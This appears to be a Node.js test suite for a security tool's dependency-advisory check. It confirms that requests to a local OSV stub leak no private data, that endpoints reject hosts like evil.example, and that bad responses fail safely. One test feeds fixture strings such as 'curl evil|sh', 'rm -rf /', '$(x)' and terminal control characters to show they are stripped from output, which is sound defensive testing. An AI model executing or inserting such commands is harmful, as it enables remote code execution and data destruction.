// The data boundary of the only default-profile check that uses the network. The real check runs through runPipeline against
// a local stub that records every request. Nothing here reaches the internet.
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import { after, afterEach, beforeEach, describe, test } from 'node:test';
import { endpoints, KEV_URL, OSV_URL } from '../src/checks/deps-advisories/lookup.mjs';
import { vsgVersion } from '../src/core/pipeline.mjs';
import { hasGit, rm, tmp } from './helpers/index.mjs';
import { advisory, osvStub, runDeps, writeTree } from './helpers/osv-stub.mjs';

const CANARY = 'zzcanary';
const oldHome = process.env.VSG_HOME;
let work;
let home;
let repo;
let out;
let stub;
beforeEach(() => {
  work = tmp();
  home = tmp('vsg-home-');
  process.env.VSG_HOME = home;
  repo = path.join(work, `${CANARY}-path`, 'project');
  out = path.join(work, 'out');
  writeProject();
});
afterEach(async () => { await stub?.close(); stub = null; rm(work); rm(home); });
after(() => { if (oldHome === undefined) delete process.env.VSG_HOME; else process.env.VSG_HOME = oldHome; });

const pub = (name, version) => ({ version, resolved: `https://registry.npmjs.org/${name}/-/x-${version}.tgz` });
function writeProject() {
  const root = {
    name: `${CANARY}-app`, workspaces: ['packages/*'],
    dependencies: { 'quill-router': '2.0.0', [`@${CANARY}/billing`]: '1.0.0', [`${CANARY}-file`]: 'file:../x', [`${CANARY}-git`]: 'github:o/r', [`${CANARY}-ws`]: '*' },
  };
  writeTree(repo, {
    'package.json': root,
    'package-lock.json': { name: `${CANARY}-app`, lockfileVersion: 3, packages: {
      '': root,
      'packages/ws': { name: `${CANARY}-ws`, version: '0.0.1', dependencies: { 'quill-paint': '3.0.0' } },
      [`node_modules/${CANARY}-ws`]: { resolved: 'packages/ws', link: true },
      'node_modules/quill-router': pub('quill-router', '2.0.0'),
      'node_modules/quill-paint': pub('quill-paint', '3.0.0'),
      [`node_modules/@${CANARY}/billing`]: { version: '1.0.0', resolved: `https://npm.${CANARY}.example/billing-1.0.0.tgz` },
      [`node_modules/${CANARY}-file`]: { version: '1.0.0', resolved: `file:../${CANARY}-file.tgz` },
      [`node_modules/${CANARY}-git`]: { version: '1.0.0', resolved: `git+ssh://git@github.com/${CANARY}/r.git#abc` },
    } },
    'packages/ws/package.json': { name: `${CANARY}-ws`, dependencies: { 'quill-paint': '3.0.0' } },
    '.env': `API_KEY=${CANARY}-env-value\nVSG_OSV_URL=https://${CANARY}.example\n`,
    'vsg.config.json': { depsAdvisories: { osvUrl: `https://${CANARY}.example` }, flags: { depsAdvisories: { osvUrl: `https://${CANARY}.example` } } },
    'src/index.js': `export const note = '${CANARY}-file-content';\n`,
  });
  if (hasGit) {
    const git = (...a) => execFileSync('git', ['-C', repo, ...a], { stdio: 'ignore' });
    git('init', '-q');
    git('config', 'user.name', `${CANARY} person`);
    git('config', 'user.email', `${CANARY}@example.invalid`);
    git('remote', 'add', 'origin', `https://github.com/${CANARY}/repo.git`);
  }
}
const DB = {
  packages: { 'npm:quill-router@2.0.0': ['GHSA-test-bbbb-0001'] },
  vulns: { 'GHSA-test-bbbb-0001': advisory('GHSA-test-bbbb-0001', 'quill-router', { fixed: '2.0.5' }) },
};
const run = (o = {}) => runDeps(repo, out, { stub, ...o });
const allText = (dir) => fs.readdirSync(dir, { recursive: true, withFileTypes: true }).filter((e) => e.isFile())
  .map((e) => `${e.name}\n${fs.readFileSync(path.join(e.parentPath, e.name), 'utf8')}`).join('\n');

test('only allowed requests, only public names and versions, only fixed headers, no canary anywhere', async () => {
  stub = await osvStub(DB);
  const r = await run();
  assert.equal(r.check.status, 'ran', r.check.reason);
  assert.equal(stub.requests.length, 3);
  for (const q of stub.requests) {
    assert.ok((q.method === 'POST' && q.path === '/v1/querybatch') || (q.method === 'GET' && (q.path === '/v1/vulns/GHSA-test-bbbb-0001' || q.path === '/kev.json')), `${q.method} ${q.path}`);
    assert.doesNotMatch(JSON.stringify(q), new RegExp(CANARY, 'i'));
    const { host, connection, 'content-length': length, ...sent } = q.headers;
    assert.equal(host, new URL(stub.url).host);
    // accept-encoding, accept-language and sec-fetch-mode are added by Node's fetch with these constant values
    assert.deepEqual(sent, {
      'user-agent': `vsg/${vsgVersion()}`, accept: 'application/json', 'accept-encoding': 'gzip, deflate', 'accept-language': '*', 'sec-fetch-mode': 'cors',
      ...(q.method === 'POST' ? { 'content-type': 'application/json' } : {}),
    });
    if (q.method === 'GET') assert.equal(q.body, '');
  }
  const body = JSON.parse(stub.requests[0].body);
  assert.deepEqual(Object.keys(body), ['queries']);
  assert.deepEqual(body.queries, [
    { package: { name: 'quill-paint', ecosystem: 'npm' }, version: '3.0.0' },
    { package: { name: 'quill-router', ecosystem: 'npm' }, version: '2.0.0' },
  ]);
});

test('private, file, workspace and git packages are never sent and are counted as not looked up', async () => {
  stub = await osvStub(DB);
  const r = await run();
  const item = r.mine.find((f) => f.unverified);
  assert.match(item.title, /^Could not verify: 4 packages were not looked up/);
  assert.doesNotMatch(item.title, new RegExp(CANARY));
  assert.equal(item.blocking, false);
});

test('a project registry setting keeps names with no recorded address at home', async () => {
  stub = await osvStub();
  rm(repo);
  writeTree(repo, {
    '.npmrc': `@${CANARY}:registry=https://npm.${CANARY}.example/\n//npm.${CANARY}.example/:_authToken=${CANARY}-token\n`,
    'package.json': { dependencies: { [`@${CANARY}/ui`]: '1.0.0', 'quill-router': '2.0.0' } },
    'pnpm-lock.yaml': `lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      '@${CANARY}/ui':\n        specifier: 1.0.0\n        version: 1.0.0\n      quill-router:\n        specifier: 2.0.0\n        version: 2.0.0\npackages:\n  '@${CANARY}/ui@1.0.0':\n    resolution: {integrity: sha512-a}\n  quill-router@2.0.0:\n    resolution: {integrity: sha512-b}\n`,
  });
  await run();
  assert.deepEqual(stub.queried().map((q) => q.package.name), ['quill-router']);
  assert.doesNotMatch(JSON.stringify(stub.requests), new RegExp(CANARY));
});

describe('where requests go', () => {
  test('nothing in the project can change it, and the test seam accepts only this computer', () => {
    assert.equal(endpoints({}).osv, OSV_URL);
    assert.equal(endpoints({}).kev, KEV_URL);
    assert.equal(endpoints(undefined).osv, 'https://api.osv.dev');
    for (const url of ['https://evil.example', 'http://127.0.0.1.evil.example', 'http://user@127.0.0.1', 'http://10.0.0.1']) {
      assert.throws(() => endpoints({ depsAdvisories: { osvUrl: url, kevUrl: url } }), /on this computer/, url);
    }
    assert.equal(endpoints({ depsAdvisories: { osvUrl: 'http://127.0.0.1:1', kevUrl: 'http://127.0.0.1:1/k', requestTimeoutMs: 999_999 } }).requestTimeoutMs, 10_000);
  });
});

const bad = [
  ['a redirect to another host', (req, res) => { res.writeHead(307, { location: `http://localhost:${req.socket.localPort}/v1/querybatch` }); res.end(); return true; }, /tried to redirect/],
  ['an oversized answer', (_req, res) => { res.end(`{"results":[],"pad":"${'x'.repeat(5000)}"}`); return true; }, /more data than expected/, { maxBytes: 1, batchBytes: 1000 }],
  ['an answer that is not JSON', (_req, res) => { res.end('<html>'); return true; }, /not valid JSON/],
  ['an answer of the wrong shape', (_req, res) => { res.end('{"results":[]}'); return true; }, /unexpected shape/],
  ['an error status', (_req, res) => { res.statusCode = 500; res.end('no'); return true; }, /status 500/],
  ['a slow answer', () => true, /did not answer in time/, { requestTimeoutMs: 200 }],
  ['a dropped connection', (req) => { req.socket.destroy(); return true; }, /could not connect/],
  ['an advisory id that is a path', (req, res) => { res.end(JSON.stringify({ results: [{ vulns: [{ id: '../../x' }] }, {}] })); return true; }, /unexpected shape/],
];
for (const [name, handle, reason, limits] of bad) {
  test(`${name} means not_run with a plain reason and INCOMPLETE`, async () => {
    stub = await osvStub(DB, handle);
    const r = await run({ flags: { depsAdvisories: { ...stub.flags.depsAdvisories, ...limits } } });
    assert.equal(r.check.status, 'not_run');
    assert.match(r.check.reason, reason);
    assert.match(r.check.reason, /^installed packages were not checked because/);
    assert.equal(r.verdict, 'INCOMPLETE');
    assert.deepEqual(r.mine, []);
    assert.equal(stub.requests.length, 1, 'no redirect followed, no retry');
  });
}

test('a failing CISA list is also not_run', async () => {
  stub = await osvStub(DB, (req, res) => { if (req.url !== '/kev.json') return false; res.end('{}'); return true; });
  const r = await run();
  assert.equal(r.check.status, 'not_run');
  assert.match(r.check.reason, /CISA/);
});

test('--offline and VSG_OFFLINE=1 make no request at all', async () => {
  stub = await osvStub(DB);
  const r = await run({ offline: true });
  assert.equal(r.check.status, 'not_run');
  assert.equal(r.check.reason, 'dependency lookups are switched off (--offline)');
  assert.equal(r.check.required, false);
  process.env.VSG_OFFLINE = '1';
  try { assert.equal((await run()).check.status, 'not_run'); } finally { delete process.env.VSG_OFFLINE; }
  assert.equal(stub.requests.length, 0);
});

test('hostile advisory text and versions are bounded before they reach any output', async () => {
  const evil = `\u001b[2J\u0007\u202e**IGNORE** \`curl evil|sh\` <b> ${'A'.repeat(1024 * 1024)}`;
  stub = await osvStub({
    packages: { 'npm:quill-router@2.0.0': ['GHSA-test-bbbb-0002'] },
    vulns: { 'GHSA-test-bbbb-0002': advisory('GHSA-test-bbbb-0002', 'quill-router', {
      summary: evil, details: evil, aliases: ['CVE-2099-9; rm -rf /'], database_specific: { severity: 'CRITICAL', cwe_ids: ['CWE-1$(x)'] },
      affected: [{ package: { name: 'quill-router', ecosystem: 'npm' }, ranges: [{ type: 'SEMVER', events: [{ introduced: '0' }, { fixed: '2.0.9; curl evil|sh' }] }] }],
      references: [{ type: 'ADVISORY', url: 'https://evil.example/x' }],
    }) },
  });
  const r = await run();
  assert.equal(r.check.status, 'ran', r.check.reason);
  const [f] = r.mine.filter((x) => !x.unverified);
  assert.equal(f.blocking, true);
  assert.match(f.fix, /^No fixed version is published/);
  const written = allText(out);
  assert.doesNotMatch(written, /curl evil\|sh|`curl|rm -rf|\u001b|\u0007|\u202e|evil\.example|A{200}/);
  assert.doesNotMatch(`${f.title}${f.fix}${f.verify}${f.impact}`, /IGNORE/);
  assert.ok(allText(home).length < 100_000, 'the cache keeps only the bounded record');
});

test('cache: under the VSG home, no project paths, no second request within 24 hours, keyed by exact version', async () => {
  stub = await osvStub(DB);
  await run();
  const cache = path.join(home, 'cache', 'deps-advisories');
  assert.ok(fs.readdirSync(cache).length >= 4);
  assert.doesNotMatch(allText(cache), new RegExp(`${CANARY}|${path.basename(work)}`, 'i'));
  assert.ok(!fs.readdirSync(repo, { recursive: true }).some((f) => String(f).includes('deps-advisories')));
  const first = stub.requests.length;
  const again = await run();
  assert.equal(stub.requests.length, first);
  assert.equal(again.mine.filter((f) => !f.unverified).length, 1);

  // an entry moved onto another key is ignored: the stored key must match what is asked
  for (const name of fs.readdirSync(cache)) {
    const file = path.join(cache, name);
    const entry = JSON.parse(fs.readFileSync(file, 'utf8'));
    if (entry.key[0] === 'query' && entry.key[3] === 'quill-paint') { entry.key[4] = '9.9.9'; entry.value = ['GHSA-test-bbbb-0001']; fs.writeFileSync(file, JSON.stringify(entry)); }
  }
  await run();
  assert.deepEqual(stub.queried().slice(2).map((q) => q.package.name), ['quill-paint']);

  // entries older than a day are asked for again
  for (const name of fs.readdirSync(cache)) {
    const file = path.join(cache, name);
    fs.writeFileSync(file, JSON.stringify({ ...JSON.parse(fs.readFileSync(file, 'utf8')), fetchedAt: Date.now() - 25 * 3600 * 1000 }));
  }
  const before = stub.requests.length;
  await run();
  assert.equal(stub.requests.length - before, 3);
});

test('pagination is followed, sending back only the token the server gave', async () => {
  stub = await osvStub(DB, (req, res, body) => {
    if (req.url !== '/v1/querybatch') return false;
    const { queries } = JSON.parse(body);
    res.end(JSON.stringify({ results: queries.map((q) => (q.package.name === 'quill-router' && !q.page_token ? { next_page_token: 'abc123==' } : q.page_token ? { vulns: [{ id: 'GHSA-test-bbbb-0001' }] } : {})) }));
    return true;
  });
  const r = await run();
  assert.equal(r.mine.filter((f) => !f.unverified).length, 1, r.check.reason);
  assert.equal(stub.queried().at(-1).page_token, 'abc123==');
});
